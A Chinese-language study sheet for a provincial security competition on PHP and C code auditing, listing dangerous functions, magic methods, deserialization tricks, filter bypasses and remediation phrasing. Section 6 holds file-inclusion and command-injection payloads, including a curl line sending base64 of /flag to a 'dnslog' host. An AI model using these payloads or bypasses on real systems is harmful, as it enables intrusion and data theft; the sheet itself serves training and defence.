> 用途：赛项模块二「应用程序安全 - 代码审计」+ 模块三 Web 题。
> 用法：赛前背这一页，不要背文档。目标不是"记住所有"，是"**能在 20 分钟内指到那一行**"。

---

## ⚠️ 赛项题型速览（先看这个，它决定你练什么）

据 2025 学年湖北省赛项样题卷（五）**任务 4：C 代码审计（40 分）**，赛项只考三问：

| # | 题目 | 你交什么 |
|---|---|---|
| 1 | 请提交存在安全漏洞的**代码行** | 抄那一行原文 |
| 2 | 请指出该代码行存在**什么漏洞** | 一个漏洞名（命令注入/栈溢出/SQL注入…） |
| 3 | 请**修改**该代码行使其变得安全 | 改好的代码 |

**关键结论：**

- ✅ **不考写利用链、不考 POP 链构造、不考搭环境复现**
- ✅ **三问合计 40 分，"指认 + 定性 + 修复"就够了**
- ✅ 素材是 **C 文件**（不是 PHP）→ 这是你的强项，要吃满
- ⚠️ 但 PHP 仍要会：模块三 web 题是 PHP 的，且其他省份/年份可能出 PHP 审计

**所以本卡优先级：§1 表 A（认危险行）> §7 修复话术 > §2 魔术方法 > §6 payload 模板（最低，可能不考）。**

---

## 0. 四步流程（只有这一个要背熟）

```
① 找输入     搜 $_GET $_POST $_COOKIE $_REQUEST $_FILES $_SERVER['QUERY_STRING']
             → 标出所有用户能控制的地方（污点源 source）

② 找终点     搜下面的 20 个危险函数
             → 标出所有危险执行的地方（sink）

③ 连路径     从 ① 到 ② 中间有没有过滤？
             → 有过滤：查表 C 能不能绕
             → 没过滤：这就是洞

④ 交三句话   · 哪一行、什么类型
             · 怎么利用（给一个 payload）
             · 怎么修（照 §7 抄）
```

**第 ④ 步的"怎么修"是白送分**——赛项评分里"给出修复建议"是独立得分点。

---

## 1. 表 A：20 个危险函数（按类记，比按字母记快）

### ① 代码执行（最危险，看到就是 RCE 候选）

| 函数                                     | 说明                            |
| -------------------------------------- | ----------------------------- |
| `eval($x)`                             | 直接把字符串当 PHP 代码执行              |
| `assert($x)`                           | PHP7 是语言结构，字符串可当代码执行（PHP8 移除） |
| `create_function($a,$b)`               | 内部 eval（PHP7.2 弃用，8.0 移除）     |
| `preg_replace($p,$r,$s)` + `/e`        | 替换内容当代码执行（PHP7 移除）            |
| `include` / `require` / `include_once` | 文件包含 = 任意代码执行（不是"读文件"！）       |
| `call_user_func($f,...)`               | 回调，`$f` 可控就能调任意函数             |
| `call_user_func_array($f,$a)`          | 同上                            |
| `array_map($f,$a)` / `usort($a,$f)`    | 回调函数                          |
| `$a()` / `${'x'}`                      | 变量函数 / 可变变量                   |
| `assert` `ob_start('...')`             | 回调                            |

### ② 命令执行

`system()` `exec()` `shell_exec()` `passthru()` `popen()` `proc_open()` `` `cmd` ``（反引号）`pcntl_exec()`

### ③ SQL 注入

`mysql_query()` `mysqli_query()` `PDO::query()` —— 关键看**是否字符串拼接**

### ④ 文件操作（任意读 / 写 / 删）

`file_get_contents()` `file_put_contents()` `fopen()` `fread()` `readfile()` `file()` `unlink()` `copy()` `rename()` `glob()` `highlight_file()` `show_source()` `move_uploaded_file()`

### ⑤ 反序列化

`unserialize()` `session_decode()` `phar://`（见 §4）

### ⑥ SSRF（让服务器去访问内网）

`curl_exec()` `file_get_contents('http://...')` `fsockopen()` `SoapClient`（CRLF 注入）

---

## 2. 表 B：魔术方法 = 触发时机（按"什么时候被自动调用"记）

| 方法               | 触发时机                                       | 一个字                |
| ---------------- | ------------------------------------------ | ------------------ |
| `__construct()`  | `new` 时                                    | 生                  |
| `__destruct()`   | 对象销毁时                                      | **死**（POP 链最常用入口）  |
| `__wakeup()`     | `unserialize()` 之后                         | **醒**（POP 链第二常用入口） |
| `__sleep()`      | `serialize()` 之前                           | 睡                  |
| `__toString()`   | 对象被当字符串（`echo`、`.` 拼接、`strlen`、`in_array`） | **转**（中转站）         |
| `__invoke()`     | 对象被当函数调（`$obj()`）                          | 调                  |
| `__get($n)`      | 读不可见/不存在属性                                 | 拿不到                |
| `__set($n,$v)`   | 写不可见属性                                     | 设不进                |
| `__isset($n)`    | `isset()/empty()` 不可见属性                    | 问不到                |
| `__unset($n)`    | `unset()` 不可见属性                            | 删不掉                |
| `__call($n,$a)`  | 调不存在的方法                                    | 找不到                |
| `__callStatic()` | 静态调不存在的方法                                  | 静态找不到              |

**口诀（背这一句）：生 → 死 → 醒 → 睡 → 转 → 调 → 拿不到 → 设不进 → 问不到 → 删不掉 → 找不到**

**赛题 90% 只用三个：`__destruct`（入口）、`__wakeup`（入口）、`__toString`（中转）。**

---

## 3. 表 C：过滤绕过（6 类）

| 过滤                                          | 绕过                                                                                    |
| ------------------------------------------- | ------------------------------------------------------------------------------------- |
| `intval()` / `(int)`                        | 基本无解 → 换思路，别硬绕                                                                        |
| 黑名单 `preg_match`                            | 数组 `?a[]=1`、大小写 `SyStEm`、`${IFS}` 代替空格、`%00` 截断、`\` 包裹、`cat</flag`、拼接 `a=c;b=at;$a$b` |
| `addslashes()` / `mysql_real_escape_string` | 宽字节注入（GBK：`%df'` → `%df%5c'`）                                                         |
| `htmlspecialchars()`                        | 只防 HTML 上下文，对命令/SQL/文件路径无效                                                            |
| `==` 弱比较                                    | `0e123==0e456`、`"1"=="1 "`、数组 `?a[]=x`、`true`、`null`、`0`                              |
| `===` 强比较                                   | 数组绕过（`"x" === ["x"]` 为 false，看逻辑方向）                                                   |

**反向技巧**：过滤只在入口做的话，找**二次注入**（存库 → 再查出来时才拼）。

---

## 4. 反序列化三件事

### 4.1 格式（手写要会）

```php
O:4:"User":2:{s:4:"name";s:5:"admin";s:3:"age";i:18;}
│ │  │      │  └ 属性名(长度)  值(长度)  属性名 值(整数)  └ 属性个数
│ │  │      └ 类名长度
│ │  └ 类名
│ └ 对象
└ O = Object

类型标记：s 字符串  i 整数  a 数组  b 布尔  d 浮点  N NULL
```

### 4.2 `__wakeup` 绕过

属性个数写得**比真实属性数多**，`__wakeup` 不执行（PHP < 7.4，CVE-2016-7124）：

```php
O:4:"User":3:{...}   // 真实只有 2 个属性，写 3 → wakeup 被跳过
```

### 4.3 `phar://` 反序列化

**任何文件操作函数**都会触发 phar 内部 metadata 反序列化，不需要 `unserialize` 出现：

```php
file_exists('phar://upload/test.phar/x')   // 就这一句就能触发 __destruct
```

可用函数：`file_exists` `is_file` `filesize` `file_get_contents` `getimagesize` `md5_file` ...
（PHP 8.0 起 `phar://` 仍需 phar 文件存在；7.x 也一样，但生成 phar 常要 `phar.readonly=0`）

### 4.4 POP 链三步

```
① 找入口：搜 unserialize() / phar://
② 找起点：哪个类的 __destruct / __wakeup 会调 $this->x->method()
③ 顺链走：$this->x->method() 里如果 sink 危险 → 构造属性 → 打通
```

---

## 5. 高频混淆点（他最容易混的，就这 8 条）

| #   | 混淆点                           | 正确认知                                                                |
| --- | ----------------------------- | ------------------------------------------------------------------- |
| 1   | `include` 是读文件？               | ❌ **是代码执行**。读到 `<?php ... ?>` 会执行；读到纯文本才输出                          |
| 2   | `__wakeup` 和 `__destruct` 谁先？ | `unserialize` 时先 `__wakeup`；对象销毁时 `__destruct`（程序结束时，**最早创建的最后销毁**） |
| 3   | `$_REQUEST` 里有 cookie？        | 取决于 php.ini `variables_order`（默认 `GP`），**别假设先后，实测**                 |
| 4   | `preg_replace /e` 还能用？        | PHP 7.0 已移除，看到就是老代码                                                 |
| 5   | `assert()` 是函数？               | PHP7 是**语言结构**（`assert($_POST[1])` 可执行），PHP8 才改成函数                  |
| 6   | 反序列化属性名大小写？                   | **严格区分**，`Name` 和 `name` 是两个属性                                      |
| 7   | `==` 和 `===` 差在哪？             | `==` 先转型再比，`"0e1"=="0"` 为 true；`===` 要类型也一致                         |
| 8   | 过滤了 `system` 就安全？             | ❌ 还有 `exec/shell_exec/passthru/\`\`/popen/proc_open`                |

---

## 6. 三个高频题型模板

### 6.1 文件包含

```php
include($_GET['file']);          // 洞
// payload: ?file=php://filter/convert.base64-encode/resource=index.php
// payload: ?file=/proc/self/environ + UA 里写马
// payload: ?file=php://input + POST 体写代码
// payload: ?file=data://text/plain,<?php system('ls');?>
// payload: ?file=../../../../etc/passwd
```

### 6.2 命令执行

```php
system("ping -c 1 ".$_GET['ip']);   // 洞
// payload: 127.0.0.1;cat /flag
// payload: 127.0.0.1|cat /flag
// payload: 127.0.0.1%0acat /flag
// 无回显：127.0.0.1;curl http://dnslog/$(cat /flag|base64|tr -d '\n')
```

### 6.3 SQL 注入（审计视角）

```php
$sql = "SELECT * FROM user WHERE id='".$_GET['id']."'";   // 洞
// 用 order by 定列数 → union select 回显
// 修复：prepare + bindValue
```

---

## 7. 修复建议话术（照抄，白送分）

| 漏洞类型        | 修复话术                                                           |
| ----------- | -------------------------------------------------------------- |
| 代码执行 / eval | 禁用 `eval`/`assert`，改为白名单映射；禁止用户输入进入代码上下文                       |
| 命令执行        | 用 `escapeshellarg()` + `escapeshellcmd()`，或改用系统 API，避免字符串拼接    |
| SQL 注入      | 使用 **PDO 预处理**（`prepare` + `bindParam`），禁止拼接                   |
| 文件包含        | 白名单固定文件名，或用 `basename()` + `realpath()` 校验路径                   |
| 文件上传        | 白名单扩展名 + MIME 校验 + 重命名 + 上传目录禁执行（`php_admin_value engine off`） |
| 反序列化        | 改用 JSON；必须用时加 `allowed_classes` 白名单                            |
| SSRF        | 白名单域名/IP，解析后校验不在内网段（`10./172.16-31./192.168./127.`）            |
| 弱类型         | 统一用 `===`，或 `hash_equals()` 比较                                 |

---

## 8. 20 分钟答题节奏（模块二里）

| 分钟    | 动作                                         |
| ----- | ------------------------------------------ |
| 0–3   | 通读代码，标出所有 `$_GET/$_POST` 出现的位置             |
| 3–8   | 搜 20 个危险函数，标出 sink                         |
| 8–15  | 连路径、判过滤、写 payload、验证（能 bash 就 bash，不能就纸上推） |
| 15–18 | 写"漏洞类型 + 位置 + payload"                     |
| 18–20 | 写修复建议（照 §7）                                |

**超 20 分钟没打通 → 挂起，记进待办，换题。** 这是止损线。

---

## 9. 和逆向的分工（你自己的判断）

| 题型 | 你的策略 |
|---|---|
| C 代码审计 / 程序逆向 | **吃满**。强项，速度要快 |
| PHP 代码审计 | 不追复杂 POP 链，严格执行四步，**指认 + 利用 + 修复** |
| Java 反序列化 | 跳过（学习成本以周计） |

**一句话：C 题拿满，PHP 题不全空。**
